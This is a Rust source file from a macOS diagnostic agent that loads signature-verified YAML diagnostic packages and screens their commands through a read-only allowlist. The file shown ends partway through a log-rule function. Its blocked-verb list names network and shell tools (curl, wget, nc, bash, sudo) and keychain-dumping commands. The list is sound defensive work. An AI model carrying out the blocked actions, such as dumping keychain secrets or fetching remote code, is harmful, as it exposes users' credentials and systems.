//! JFX-Diagnostic package scanner.
//!
//! Loads `.yaml` JFX-Diagnostic packages from a configured directory,
//! parses their detection rules, evaluates them against the current system,
//! and converts matched diagnostics into the engine's `Issue` format.
//!
//! This bridges the JFX two-type architecture into the native scan engine:
//! native Rust checks run alongside JFX-Diagnostic packages, and results
//! are merged before returning to the UI.
//!
//! Packages with `type: log` rules (log signatures) are not evaluated here:
//! the unified log is collected once per scan by `checks::log_errors`, which
//! evaluates them against that snapshot via [`evaluate_package_in`].

use super::detection;
use super::engine::Issue;
use super::health_signals::HealthSignals;
use crate::safety::{ast_analyzer, pattern_rules};
use crate::security::{command_whitelist, signatures};
use regex::Regex;
use serde::Deserialize;
use std::io::Read;
use std::path::{Path, PathBuf};
use tracing::{debug, info, warn};

/// Maximum JFX-Diagnostic YAML file size (2 MiB).
const MAX_DIAGNOSTIC_YAML_BYTES: u64 = 2 * 1024 * 1024;
/// Maximum JFX-Diagnostic `.sig` file size (512 bytes — base64 Ed25519 signature is ~88 bytes).
const MAX_DIAGNOSTIC_SIG_BYTES: u64 = 512;

/// Maximum number of on-disk JFX-Diagnostic packages loaded per scan.
const MAX_DIAGNOSTIC_PACKAGES: usize = 256;

/// Read-only allowlist for diagnostic commands.
/// Multi-mode macOS utilities are narrowed to explicit read-only subcommands
/// so diagnostics can never write plists, strip quarantine xattrs, disable
/// Gatekeeper, mutate sysctl/network settings, or delete snapshots.
const DIAGNOSTIC_READONLY_ALLOWLIST: &[&str] = &[
  "cat",
  "csrutil status",
  "defaults read",
  "df",
  "diskutil list",
  "diskutil info",
  "du",
  "fdesetup status",
  "file",
  "find",
  "getconf",
  "grep",
  "head",
  "hostname",
  "ifconfig",
  "ioreg",
  "kextstat",
  "last",
  "launchctl list",
  "launchctl print",
  "log show",
  "ls",
  "lsof",
  "mdls",
  "mdutil -s",
  "mdfind",
  "networksetup -listallnetworkservices",
  "networksetup -listallhardwareports",
  "networksetup -getinfo",
  "networksetup -getdnsservers",
  "networksetup -getwebproxy",
  "networksetup -getsecurewebproxy",
  "networksetup -getairportnetwork",
  "nvram -p",
  "plutil -lint",
  "plutil -p",
  "pmset -g",
  "profiles status",
  "profiles list",
  "profiles show",
  "ps",
  "pwd",
  "readlink",
  "scutil --dns",
  "scutil --proxy",
  "scutil --nwi",
  "scutil --get",
  "security list-keychains",
  "security default-keychain",
  "security show-keychain-info",
  "softwareupdate -l",
  "softwareupdate --list",
  "spctl --status",
  "stat",
  "sw_vers",
  "sysctl",
  "system_profiler",
  "tail",
  "tmutil status",
  "tmutil listlocalsnapshots",
  "tmutil destinationinfo",
  "tmutil latestbackup",
  "top",
  "uname",
  "uptime",
  "vm_stat",
  "wc",
  "which",
  "who",
  "whoami",
  "xattr",
];

/// Blocked verbs that must never appear in diagnostic commands.
const DIAGNOSTIC_BLOCKED_VERBS: &[&str] = &[
  "awk",
  "bash",
  "chmod",
  "chown",
  "cp",
  "curl",
  "dd",
  "defaults write",
  "defaults delete",
  "diskutil erase",
  "diskutil erasedisk",
  "diskutil partitiondisk",
  "diskutil unmount",
  "dscl",
  "eval",
  "exec",
  "halt",
  "hdiutil",
  "install",
  "installer",
  "kill",
  "killall",
  "launchctl load",
  "launchctl unload",
  "launchctl remove",
  "mkfs",
  "mkdir",
  "mktemp",
  "mount",
  "mv",
  "nc",
  "nohup",
  "open",
  "osascript",
  "osqueryi",
  "pbcopy",
  "pkill",
  "poweroff",
  "python",
  "python3",
  "reboot",
  "rm",
  "rmdir",
  "rsync",
  "scp",
  "security dump",
  "security dump-keychain",
  "security export",
  "security find",
  "security find-generic-password",
  "security find-internet-password",
  "sed",
  "sh",
  "shutdown",
  "sqlite3",
  "su",
  "sudo",
  "sysctl -w",
  "tee",
  "touch",
  "umount",
  "wget",
  "write",
  "xattr -w",
  "xattr -d",
  "xattr -c",
  "zsh",
];

/// Check if a command from a JFX-Diagnostic YAML is safe to execute.
/// Returns Ok(()) if safe, Err(reason) if blocked.
pub(crate) fn diagnostic_command_safety_check(command: &str) -> Result<(), String> {
  let trimmed = command.trim();
  if trimmed.is_empty() {
    return Err("empty command".to_string());
  }

  // Reject shell metacharacters and control characters before tokenization.
  // Diagnostic commands are executed directly via Command::new (no shell), so
  // pipes, redirects, command chaining, and substitutions are never allowed.
  for meta in &[
    "&&", "||", "|", ";", "`", "$(", "${", ">", ">>", "<", "<<", "\0", "\r", "\n",
  ] {
    if trimmed.contains(meta) {
      return Err(format!(
        "diagnostic command blocked: shell meta-character '{meta}' not allowed in diagnostics"
      ));
    }
  }

  let tokens = shlex::split(trimmed).ok_or_else(|| {
    "diagnostic command blocked: malformed quoting in diagnostic command".to_string()
  })?;
  let Some((program, args)) = tokens.split_first() else {
    return Err("empty command".to_string());
  };

  // Require bare command name or trusted system directory (blocks /tmp/evil/ls, ./cat, etc.)
  if !command_whitelist::is_trusted_command_path(program) {
    return Err(format!(
      "diagnostic command blocked: untrusted command path '{program}'"
    ));
  }

  let base_cmd = command_whitelist::base_command_name(program).to_lowercase();
  let arg_refs: Vec<&str> = args.iter().map(String::as_str).collect();
  let first_arg_lower = args.first().map(|a| a.to_lowercase());
  let cmd_with_sub = first_arg_lower
    .as_deref()
    .map(|sub| format!("{base_cmd} {sub}"));

  // Shell interpreters are always blocked
  let policy = command_whitelist::policy();
  if policy.is_shell_interpreter(&base_cmd) {
    return Err(format!(
      "diagnostic command blocked: shell interpreter '{base_cmd}' is not allowed"
    ));
  }

  // Check against blocked verbs using normalized tokenized base command & subcommand
  for blocked in DIAGNOSTIC_BLOCKED_VERBS {
    if blocked.contains(' ') {
      if cmd_with_sub.as_deref() == Some(*blocked) {
        return Err(format!(
          "diagnostic command blocked: '{blocked}' is not a read-only operation"
        ));
      }
    } else if base_cmd == *blocked {
      return Err(format!(
        "diagnostic command blocked: '{blocked}' is not a read-only operation"
      ));
    }
  }

  // Check against read-only allowlist
  let on_allowlist = DIAGNOSTIC_READONLY_ALLOWLIST.iter().any(|allowed| {
    if allowed.contains(' ') {
      cmd_with_sub.as_deref() == Some(*allowed)
    } else {
      base_cmd == *allowed
    }
  });

  if !on_allowlist {
    return Err(format!(
      "diagnostic command blocked: '{base_cmd}' is not on the read-only allowlist"
    ));
  }

  // Block dangerous command-specific flags (e.g., find -exec/-delete, security non-read-only)
  if let Some(reason) = command_whitelist::check_dangerous_subcommand_flags(&base_cmd, &arg_refs) {
    return Err(format!("diagnostic command blocked: {reason}"));
  }

  // Enforce all-argument read-only invariants on multi-flag utilities
  match base_cmd.as_str() {
    "xattr" => {
      for arg in &arg_refs {
        let lower = arg.to_lowercase();
        if lower == "-w"
          || lower == "-d"
          || lower == "-c"
          || (lower.starts_with('-')
            && !lower.starts_with("--")
            && lower[1..].chars().any(|c| matches!(c, 'w' | 'd' | 'c')))
        {
          return Err(format!(
            "diagnostic command blocked: xattr write/delete flag '{arg}' is not read-only"
          ));
        }
      }
    }
    "sysctl" => {
      for arg in &arg_refs {
        let lower = arg.to_lowercase();
        if lower == "-w" || arg.contains('=') {
          return Err(format!(
            "diagnostic command blocked: sysctl mutation argument '{arg}' is not read-only"
          ));
        }
      }
    }
    "plutil" => {
      for arg in &arg_refs {
        let lower = arg.to_lowercase();
        if matches!(
          lower.as_str(),
          "-create" | "-replace" | "-insert" | "-remove" | "-convert" | "-o" | "-extract"
        ) {
          return Err(format!(
            "diagnostic command blocked: plutil write flag '{arg}' is not read-only"
          ));
        }
      }
    }
    "ifconfig" => {
      for arg in &arg_refs {
        let lower = arg.to_lowercase();
        if matches!(
          lower.as_str(),
          "up"
            | "down"
            | "inet"
            | "inet6"
            | "ether"
            | "lladdr"
            | "mtu"
            | "media"
            | "alias"
            | "-alias"
            | "destroy"
            | "create"
            | "add"
            | "delete"
        ) {
          return Err(format!(
            "diagnostic command blocked: ifconfig mutation token '{arg}' is not read-only"
          ));
        }
      }
    }
    _ => {}
  }

  // Block denied and sensitive read paths across all arguments
  for arg in &arg_refs {
    for candidate in command_whitelist::extract_arg_path_candidates(arg) {
      if policy.is_sensitive_read_path(candidate) {
        return Err(format!(
          "diagnostic command blocked: sensitive or denied path '{arg}'"
        ));
      }
    }
  }

  // L1 safety: pattern rules (catches catastrophic commands)
  let joined_args = args.join(" ");
  let l1 = pattern_rules::analyze_command(&base_cmd, &[joined_args.as_str()]);
  if let pattern_rules::PatternVerdict::Block {
    category, reason, ..
  } = l1
  {
    return Err(format!(
      "diagnostic command blocked by L1 safety ({category}): {reason}"
    ));
  }

  // L2 safety: AST analysis (blast radius scoring)
  let l2 = ast_analyzer::analyze_command(&base_cmd, &arg_refs);
  if let ast_analyzer::AstAction::Block { reason } = &l2.action {
    return Err(format!(
      "diagnostic command blocked by L2 safety (blast_radius={}): {reason}",
      l2.blast_radius
    ));
  }

  Ok(())
}

/// Default directory for JFX-Diagnostic packages.
/// Users and the platform can drop `.yaml` files here.
const DEFAULT_DIAGNOSTICS_DIR: &str = ".justfixit/diagnostics";

/// Strictly decode a 64-character ASCII hex Ed25519 public key into 32 bytes.
/// Returns `None` on any invalid length, non-ASCII byte, or invalid hex digit.
fn decode_hex_key_32(hex_key: &str) -> Option<[u8; 32]> {
  let trimmed = hex_key.trim();
  if trimmed.len() != 64 || !trimmed.is_ascii() {
    return None;
  }
  let mut key_bytes = [0u8; 32];
  for (i, chunk) in trimmed.as_bytes().chunks_exact(2).enumerate() {
    let hex_str = std::str::from_utf8(chunk).ok()?;
    key_bytes[i] = u8::from_str_radix(hex_str, 16).ok()?;
  }
  Some(key_bytes)
}

/// Load all trusted Ed25519 public keys for diagnostic package verification.
///
/// Resolves via [`crate::cache::resolve_all_trusted_jfx_keys`] so administrator-owned
/// `catalog-policy.json` self-hosted pins (and official rotation keys in official mode)
/// apply consistently across scanner verification — never reading user-writable keys
/// under `~/.justfixit/keys/` and never falling back to official keys when a self-hosted
/// pin is active or malformed.
fn load_trusted_public_keys() -> Vec<[u8; 32]> {
  let mut out = Vec::new();
  for hex_key in crate::cache::resolve_all_trusted_jfx_keys() {
    match decode_hex_key_32(&hex_key) {
      Some(bytes) => {
        if !out.contains(&bytes) {
          out.push(bytes);
        }
      }
      None => {
        warn!("trusted diagnostic signing key is malformed (expected 64 valid hex chars)");
      }
    }
  }
  out
}

/// Read a regular, non-symlink file up to `max_bytes`.
/// On Unix, opens with `O_NOFOLLOW | O_NONBLOCK` and validates `file.metadata()`
/// on the opened file descriptor to prevent symlink-swap TOCTOU and FIFO hangs.
fn read_bounded_regular_file(path: &Path, max_bytes: u64) -> Result<Vec<u8>, String> {
  let pre_meta = std::fs::symlink_metadata(path)
    .map_err(|e| format!("failed to stat {}: {e}", path.display()))?;
  if pre_meta.file_type().is_symlink() {
    return Err(format!("refusing to read symlink: {}", path.display()));
  }
  if !pre_meta.file_type().is_file() {
    return Err(format!(
      "refusing to read non-regular file: {}",
      path.display()
    ));
  }

  let mut opts = std::fs::OpenOptions::new();
  opts.read(true);
  #[cfg(unix)]
  {
    use std::os::unix::fs::OpenOptionsExt;
    opts.custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK);
  }
  let file = opts
    .open(path)
    .map_err(|e| format!("failed to open {}: {e}", path.display()))?;
  let meta = file
    .metadata()
    .map_err(|e| format!("failed to fstat {}: {e}", path.display()))?;
  if !meta.file_type().is_file() {
    return Err(format!(
      "refusing to read non-regular file: {}",
      path.display()
    ));
  }
  if meta.len() > max_bytes {
    return Err(format!(
      "file {} exceeds maximum size ({} > {} bytes)",
      path.display(),
      meta.len(),
      max_bytes
    ));
  }
  let mut buf = Vec::with_capacity(meta.len().min(max_bytes) as usize);
  file
    .take(max_bytes + 1)
    .read_to_end(&mut buf)
    .map_err(|e| format!("failed to read {}: {e}", path.display()))?;
  if buf.len() as u64 > max_bytes {
    return Err(format!(
      "file {} grew past maximum size ({} bytes)",
      path.display(),
      max_bytes
    ));
  }
  Ok(buf)
}

/// Verify the Ed25519 signature of a JFX-Diagnostic YAML file.
/// The signature file is expected at `<yaml_path>.sig` in base64 encoding.
/// Returns Ok(()) if valid, Err(reason) if invalid, symlinked, oversized, or missing.
fn verify_diagnostic_signature(
  yaml_path: &Path,
  content: &[u8],
  public_key: &[u8; 32],
) -> Result<(), String> {
  let sig_path = yaml_path.with_extension(format!(
    "{}.sig",
    yaml_path.extension().unwrap_or_default().to_string_lossy()
  ));

  let sig_raw = read_bounded_regular_file(&sig_path, MAX_DIAGNOSTIC_SIG_BYTES).map_err(|e| {
    format!(
      "signature file invalid or not found ({}): {e}",
      sig_path.display()
    )
  })?;
  let sig_b64 =
    std::str::from_utf8(&sig_raw).map_err(|e| format!("signature file is not valid UTF-8: {e}"))?;

  let sig_bytes =
    base64::Engine::decode(&base64::engine::general_purpose::STANDARD, sig_b64.trim())
      .map_err(|e| format!("invalid base64 signature: {e}"))?;

  signatures::verify_signature(public_key, content, &sig_bytes)
    .map_err(|e| format!("signature verification failed: {e}"))
}

/// Where a diagnostic package came from.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub enum PackageOrigin {
  /// Compiled into the agent binary.
  #[default]
  Builtin,
  /// Loaded from the diagnostics directory after its signature verified.
  Disk,
}

impl PackageOrigin {
  pub fn as_str(self) -> &'static str {
    match self {
      Self::Builtin => "builtin",
      Self::Disk => "disk",
    }
  }
}

/// A parsed JFX-Diagnostic package (YAML schema from JFX_DIAGNOSTIC_SPEC.md).
#[derive(Debug, Deserialize)]
pub struct JfxDiagnosticPackage {
  pub id: String,
  pub title: String,
  #[serde(default)]
  pub version: String,
  pub description: String,
  #[serde(default)]
  pub category: String,
  #[serde(default)]
  pub tags: Vec<String>,
  pub detect: DetectBlock,
  #[serde(default)]
  pub severity: SeverityBlock,
  #[serde(default)]
  pub resolved_by: Vec<String>,
  #[serde(default)]
  pub platform: Option<PlatformBlock>,
  #[serde(skip)]
  pub origin: PackageOrigin,
}

#[derive(Debug, Deserialize)]
pub struct DetectBlock {
  #[serde(default = "default_mode")]
  pub mode: String,
  pub rules: Vec<DetectionRule>,
  #[serde(default)]
  pub exclusions: Vec<DetectionRule>,
}

fn default_mode() -> String {
  "any".to_string()
}

#[derive(Debug, Clone, Default, Deserialize)]
pub struct DetectionRule {
  #[serde(rename = "type")]
  pub rule_type: String,
  #[serde(default)]
  pub description: String,
  #[serde(default)]
  pub command: String,
  #[serde(default)]
  pub query: String,
  #[serde(default)]
  pub path: String,
  #[serde(default)]
  pub key: String,
  #[serde(default)]
  pub expected: String,
  #[serde(rename = "match", default)]
  pub match_mode: String,
  #[serde(default)]
  pub check: String,
  #[serde(default)]
  pub value: String,
  #[serde(default)]
  pub name: String,
  #[serde(default)]
  pub condition: String,
  #[serde(default)]
  pub threshold: Option<f64>,
  #[serde(default)]
  pub process: String,
  #[serde(default)]
  pub subsystem: String,
  #[serde(default)]
  pub message_regex: String,
  #[serde(default)]
  pub window: String,
  #[serde(default)]
  pub min_count: Option<usize>,
  #[serde(default)]
  pub min: Option<usize>,
  #[serde(default)]
  pub sustained: bool,
  #[serde(default)]
  pub operator: String,
  #[serde(default)]
  pub checks: Vec<DetectionRule>,
}

#[derive(Debug, Default, Deserialize)]
pub struct SeverityBlock {
  #[serde(default = "default_severity_level")]
  pub level: String,
  #[serde(default)]
  pub score: f64,
  #[serde(default)]
  pub user_impact: String,
}

fn default_severity_level() -> String {
  "medium".to_string()
}

#[derive(Debug, Deserialize)]
pub struct PlatformBlock {
  #[serde(default)]
  pub os: Vec<String>,
}

/// Resolve the diagnostics directory path.
/// Fails closed (returns empty path) if no user home directory can be resolved
/// rather than falling back to world-writable `/tmp`.
pub fn diagnostics_dir() -> PathBuf {
  if let Ok(home) = std::env::var("HOME")
    && !home.is_empty()
  {
    return PathBuf::from(home).join(DEFAULT_DIAGNOSTICS_DIR);
  }
  if let Some(home) = dirs::home_dir() {
    return home.join(DEFAULT_DIAGNOSTICS_DIR);
  }
  PathBuf::new()
}

/// Whether packages in the diagnostics directory can load at all: only when
/// at least one trusted signing key is resolved.
pub fn disk_diagnostics_enabled() -> bool {
  !load_trusted_public_keys().is_empty()
}

/// Load the signature-verified JFX-Diagnostic YAML files from `dir`.
pub fn load_packages(dir: &Path) -> Vec<JfxDiagnosticPackage> {
  load_packages_with_keys(dir, &load_trusted_public_keys())
}

/// Without a trusted key nothing is loaded from disk: an unsigned package is
/// never executed.
pub fn load_packages_with_key(
  dir: &Path,
  trusted_key: Option<&[u8; 32]>,
) -> Vec<JfxDiagnosticPackage> {
  match trusted_key {
    Some(key) => load_packages_with_keys(dir, std::slice::from_ref(key)),
    None => load_packages_with_keys(dir, &[]),
  }
}

/// Load the signature-verified JFX-Diagnostic YAML files from `dir` accepting
/// any signature verified by at least one key in `trusted_keys`.
pub fn load_packages_with_keys(dir: &Path, trusted_keys: &[[u8; 32]]) -> Vec<JfxDiagnosticPackage> {
  let mut packages = Vec::new();
  if dir.as_os_str().is_empty() {
    return packages;
  }
  if trusted_keys.is_empty() {
    debug!(dir = %dir.display(), "no trusted signing key — on-disk JFX-Diagnostic packages are not loaded");
    return packages;
  }

  if let Ok(dir_meta) = std::fs::symlink_metadata(dir) {
    if dir_meta.file_type().is_symlink() || !dir_meta.file_type().is_dir() {
      warn!(dir = %dir.display(), "refusing to load JFX-Diagnostic packages from symlinked or non-directory path");
      return packages;
    }
  }

  let entries = match std::fs::read_dir(dir) {
    Ok(e) => e,
    Err(e) => {
      debug!(dir = %dir.display(), error = %e, "diagnostics dir not readable, skipping JFX diagnostics");
      return packages;
    }
  };

  for entry in entries.flatten() {
    if packages.len() >= MAX_DIAGNOSTIC_PACKAGES {
      warn!(
        dir = %dir.display(),
        max = MAX_DIAGNOSTIC_PACKAGES,
        "reached maximum on-disk JFX-Diagnostic package count; ignoring remaining files"
      );
      break;
    }
    let path = entry.path();
    let is_yaml = path
      .extension()
      .is_some_and(|ext| ext == "yaml" || ext == "yml");

    if !is_yaml {
      continue;
    }

    // Read content with symlink, non-regular-file, and size-cap enforcement
    let content = match read_bounded_regular_file(&path, MAX_DIAGNOSTIC_YAML_BYTES) {
      Ok(c) => c,
      Err(e) => {
        warn!(path = %path.display(), error = %e, "failed to read JFX-Diagnostic package");
        continue;
      }
    };

    let mut verified = false;
    let mut last_err = String::new();
    for key in trusted_keys {
      match verify_diagnostic_signature(&path, &content, key) {
        Ok(()) => {
          verified = true;
          break;
        }
        Err(reason) => {
          last_err = reason;
        }
      }
    }
    if verified {
      debug!(path = %path.display(), "JFX-Diagnostic signature verified");
    } else {
      warn!(
          path = %path.display(),
          reason = %last_err,
          "REJECTED unsigned/invalid JFX-Diagnostic package — signature verification failed"
      );
      continue;
    }

    let content_str = match std::str::from_utf8(&content) {
      Ok(s) => s,
      Err(e) => {
        warn!(path = %path.display(), error = %e, "JFX-Diagnostic package is not valid UTF-8");
        continue;
      }
    };

    match parse_package(content_str, &path) {
      Ok(mut pkg) => {
        debug!(id = %pkg.id, path = %path.display(), "loaded JFX-Diagnostic package");
        pkg.origin = PackageOrigin::Disk;
        packages.push(pkg);
      }
      Err(e) => {
        warn!(path = %path.display(), error = %e, "failed to parse JFX-Diagnostic package");
      }
    }
  }

  debug!(count = packages.len(), dir = %dir.display(), "loaded JFX-Diagnostic packages");
  packages
}

fn parse_package(content: &str, path: &Path) -> Result<JfxDiagnosticPackage, String> {
  serde_yaml_ng::from_str(content)
    .map_err(|e| format!("YAML parse error in {}: {e}", path.display()))
}

// load_single_package replaced by parse_package() + signature verification in load_packages()

/// Check if a diagnostic package targets the current OS.
fn matches_current_platform(pkg: &JfxDiagnosticPackage) -> bool {
  let platform = match &pkg.platform {
    Some(p) => p,
    None => return true, // No platform constraint = runs everywhere
  };

  if platform.os.is_empty() {
    return true;
  }

  let current_os = if cfg!(target_os = "macos") {
    "macos"
  } else if cfg!(target_os = "windows") {
    "windows"
  } else {
    "linux"
  };

  platform
    .os
    .iter()
    .any(|os| os.eq_ignore_ascii_case(current_os))
}

/// Convert a JFX-Diagnostic detection rule into the DSL string format
/// that `detection::evaluate_rules` understands.
fn rule_to_detection_string(rule: &DetectionRule) -> Option<String> {
  match rule.rule_type.as_str() {
    "command" => {
      let cmd = &rule.command;
      if cmd.is_empty() {
        return None;
      }
      // SECURITY: validate diagnostic commands through safety pipeline
      if let Err(reason) = diagnostic_command_safety_check(cmd) {
        warn!(
            command = %cmd,
            reason = %reason,
            "JFX-Diagnostic command blocked by safety pipeline"
        );
        return None;
      }
      if cmd.contains('\'') {
        warn!(
          command = %cmd,
          "JFX-Diagnostic command with single quote cannot be represented in string DSL"
        );
        return None;
      }
      let match_mode = if rule.match_mode.is_empty() {
        "contains"
      } else {
        &rule.match_mode
      };
      let expected = &rule.expected;
      Some(format!("RUN_COMMAND '{cmd}' {match_mode} '{expected}'"))
    }
    "file" => {
      let path = &rule.path;
      if path.is_empty() {
        return None;
      }
      let check = if rule.check.is_empty() {
        "exists"
      } else {
        &rule.check
      };
      match check {
        "exists" => Some(format!("CHECK_FILE exists {path}")),
        "not_exists" => Some(format!("CHECK_FILE missing {path}")),
        "size_gt" => Some(format!("CHECK_DIR_SIZE {path} {}", rule.value)),
        _ => Some(format!("CHECK_FILE exists {path}")),
      }
    }
    "plist" => {
      let path = &rule.path;
      let key = &rule.key;
      if path.is_empty() || key.is_empty() {
        return None;
      }
      let match_mode = if rule.match_mode.is_empty() {
        "equals"
      } else {
        &rule.match_mode
      };
      Some(format!(
        "CHECK_PLIST {path} {key} {match_mode} {}",
        rule.expected
      ))
    }
    "process" => {
      let name = &rule.name;
      if name.is_empty() {
        return None;
      }
      let condition = if rule.condition.is_empty() {
        "running"
      } else {
        &rule.condition
      };
      match rule.threshold {
        Some(t) => Some(format!("CHECK_PROCESS {name} {condition} {t}")),
        None => Some(format!("CHECK_PROCESS {name} {condition}")),
      }
    }
    "osquery" => {
      // osquery rules are disabled because `osqueryi` is blocked by the read-only
      // diagnostic policy; keep validation here so any caller still fails closed.
      let query = &rule.query;
      if query.is_empty() {
        return None;
      }
      let full_cmd = format!("osqueryi --json \"{query}\"");
      if let Err(reason) = diagnostic_command_safety_check(&full_cmd) {
        warn!(
            query = %query,
            reason = %reason,
            "JFX-Diagnostic osquery command blocked by safety pipeline"
        );
        return None;
      }
      Some(format!("RUN_COMMAND '{full_cmd}' not_contains '[]'"))
    }
    _ => {
      debug!(rule_type = %rule.rule_type, "unsupported JFX-Diagnostic rule type");
      None
    }
  }
}

/// Severity level string → numeric (matches Issue.severity: 0=critical, 1=warning, 2=info).
fn severity_to_numeric(level: &str) -> u8 {
  match level.to_lowercase().as_str() {
    "critical" => 0,
    "high" => 0,
    "medium" => 1,
    "low" => 2,
    "info" => 2,
    _ => 1,
  }
}

/// Window of the unified-log snapshot collected once per scan by
/// `checks::log_errors`. Log rules must declare this window (or omit it).
pub const LOG_SNAPSHOT_WINDOW: &str = "1h";

/// `process: "*"` in a log rule: evaluate the package once per process.
pub const ANY_PROCESS: &str = "*";
const PROCESS_VAR: &str = "${process}";
const SYMPTOM_VAR: &str = "${symptom}";

/// First-party diagnostic packages compiled into the (signed) agent binary.
/// Order matters to the log classifier: specific signatures first, then the
/// per-process health package.
const BUILTIN_PACKAGES: &[(&str, &str)] = &[
  (
    "jfxd-justfixit-logs-cfprefsd-benign.yaml",
    include_str!("../../diagnostics/jfxd-justfixit-logs-cfprefsd-benign.yaml"),
  ),
  (
    "jfxd-justfixit-logs-cfprefsd-unreadable-plist.yaml",
    include_str!("../../diagnostics/jfxd-justfixit-logs-cfprefsd-unreadable-plist.yaml"),
  ),
  (
    "jfxd-justfixit-logs-process-health.yaml",
    include_str!("../../diagnostics/jfxd-justfixit-logs-process-health.yaml"),
  ),
];

/// Error-level log entries from one process that share a message template.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct LogCluster {
  pub process: String,
  pub subsystem: String,
  pub template: String,
  /// One representative raw message (first 4096 chars); `message_regex` matches against it.
  pub sample: String,
  pub count: usize,
}

/// What a package is evaluated against.
#[derive(Debug, Clone, Copy, Default)]
pub struct EvalContext<'a> {
  /// The scan's unified-log snapshot; without it, log rules are ignored.
  pub logs: Option<&'a [LogCluster]>,
  /// Clusters already claimed by an earlier package (parallel to `logs`).
  /// Per-process log rules only count clusters nobody claimed yet.
  pub claimed: Option<&'a [bool]>,
  /// Crash reports, abnormal exits and CPU for this scan.
  pub signals: Option<&'a HealthSignals>,
  /// The process `${process}` and `process: "*"` are bound to.
  pub process: Option<&'a str>,
}

/// A package whose detection fired (rules matched, no exclusion matched).
#[derive(Debug, Clone, Default)]
pub struct Detection {
  pub evidence: Vec<String>,
  /// Indices of the log clusters claimed by the package's matched log rules.
  pub claimed: Vec<usize>,
  /// Plain-English symptoms from the matched health rules ("crashed 3 times in the last hour").
  pub symptoms: Vec<String>,
}

#[derive(Debug, Default)]
struct RuleEval {
  matched: bool,
  detail: String,
  claimed: Vec<usize>,
  symptoms: Vec<String>,
}

pub fn builtin_packages() -> Vec<JfxDiagnosticPackage> {
  BUILTIN_PACKAGES
    .iter()
    .filter_map(|(name, yaml)| match parse_package(yaml, Path::new(name)) {
      Ok(pkg) => Some(pkg),
      Err(e) => {
        warn!(package = name, error = %e, "built-in JFX-Diagnostic package failed to parse");
        None
      }
    })
    .collect()
}

/// Built-in packages plus those loaded (and signature-checked) from `dir`.
/// A loaded package with the same id replaces the built-in one.
pub fn all_packages(dir: &Path) -> Vec<JfxDiagnosticPackage> {
  all_packages_with_keys(dir, &load_trusted_public_keys())
}

pub fn all_packages_with_key(
  dir: &Path,
  trusted_key: Option<&[u8; 32]>,
) -> Vec<JfxDiagnosticPackage> {
  match trusted_key {
    Some(key) => all_packages_with_keys(dir, std::slice::from_ref(key)),
    None => all_packages_with_keys(dir, &[]),
  }
}

pub fn all_packages_with_keys(dir: &Path, trusted_keys: &[[u8; 32]]) -> Vec<JfxDiagnosticPackage> {
  let loaded = load_packages_with_keys(dir, trusted_keys);
  let mut packages: Vec<JfxDiagnosticPackage> = builtin_packages()
    .into_iter()
    .filter(|b| !loaded.iter().any(|l| l.id == b.id))
    .collect();
  packages.extend(loaded);
  packages
}

fn any_rule(rules: &[DetectionRule], pred: &dyn Fn(&DetectionRule) -> bool) -> bool {
  rules.iter().any(|r| pred(r) || any_rule(&r.checks, pred))
}

pub fn is_log_package(pkg: &JfxDiagnosticPackage) -> bool {
  any_rule(&pkg.detect.rules, &|r| r.rule_type == "log")
}

/// A package with a `process: "*"` log rule is evaluated once per process.
pub fn is_per_process_package(pkg: &JfxDiagnosticPackage) -> bool {
  any_rule(&pkg.detect.rules, &|r| {
    r.rule_type == "log" && r.process == ANY_PROCESS
  })
}

/// `min_count` of the package's first `process: "*"` log rule.
pub fn per_process_min_count(pkg: &JfxDiagnosticPackage) -> Option<usize> {
  pkg
    .detect
    .rules
    .iter()
    .find(|r| r.rule_type == "log" && r.process == ANY_PROCESS)
    .map(|r| r.min_count.unwrap_or(1).max(1))
}

/// Title for a list of packages, where no process is bound.
pub fn display_title(pkg: &JfxDiagnosticPackage) -> String {
  const UNBOUND: &str = "An app or service";
  pkg
    .title
    .replace(&format!("\"{PROCESS_VAR}\""), UNBOUND)
    .replace(PROCESS_VAR, UNBOUND)
}

pub fn is_info(pkg: &JfxDiagnosticPackage) -> bool {
  pkg.severity.level.eq_ignore_ascii_case("info")
}

/// The log-signature package that produced `issue_id`, if any. Per-process
/// packages issue `<package id>-<process>` ids.
pub fn log_package_for_issue<'a>(
  issue_id: &str,
  packages: &'a [JfxDiagnosticPackage],
) -> Option<&'a JfxDiagnosticPackage> {
  packages.iter().filter(|p| is_log_package(p)).find(|p| {
    issue_id == p.id
      || (is_per_process_package(p)
        && issue_id
          .strip_prefix(p.id.as_str())
          .is_some_and(|rest| rest.starts_with('-')))
  })
}

/// Log-signature packages for the current platform, for the log classifier.
pub fn log_signature_packages(dir: &Path) -> Vec<JfxDiagnosticPackage> {
  all_packages(dir)
    .into_iter()
    .filter(|p| matches_current_platform(p) && is_log_package(p))
    .collect()
}

fn window_minutes(window: &str) -> Option<u64> {
  let window = window.trim();
  let unit = window.chars().last()?;
  let value: u64 = window[..window.len() - unit.len_utf8()].parse().ok()?;
  match unit {
    'm' => Some(value),
    'h' => value.checked_mul(60),
    'd' => value.checked_mul(60 * 24),
    _ => None,
  }
}

fn window_phrase(minutes: u64) -> String {
  let unit = |n: u64, one: &str, many: &str| match n {
    1 => one.to_string(),
    _ => format!("{n} {many}"),
  };
  if minutes % (60 * 24) == 0 {
    unit(minutes / (60 * 24), "day", "days")
  } else if minutes % 60 == 0 {
    unit(minutes / 60, "hour", "hours")
  } else {
    unit(minutes, "minute", "minutes")
  }
}

fn times(count: usize) -> String {
  match count {
    1 => "once".to_string(),
    2 => "twice".to_string(),
    n => format!("{n} times"),
  }
}

fn rule_window(rule: &DetectionRule) -> &str {
  if rule.window.is_empty() {
    LOG_SNAPSHOT_WINDOW
  } else {
    &rule.window
  }
}

fn is_snapshot_window(window: &str) -> bool {
  window_minutes(window) == window_minutes(LOG_SNAPSHOT_WINDOW)
}

/// Resolve a rule's process field: `*` and `${process}` take the bound
/// process. `None` when a binding is needed but the package is not being
/// evaluated per process.
fn bound_process<'a>(field: &'a str, ctx: &EvalContext<'a>) -> Option<&'a str> {
  if field == ANY_PROCESS || field == PROCESS_VAR {
    return ctx.process;
  }
  (!field.is_empty()).then_some(field)
}

fn evaluate_log_rule(rule: &DetectionRule, ctx: &EvalContext<'_>) -> Option<RuleEval> {
  let clusters = ctx.logs?;
  let per_process = rule.process == ANY_PROCESS || rule.process == PROCESS_VAR;
  if rule.process.is_empty() || (!per_process && rule.message_regex.is_empty()) {
    warn!(description = %rule.description, "log rule needs process and message_regex — skipped");
    return None;
  }
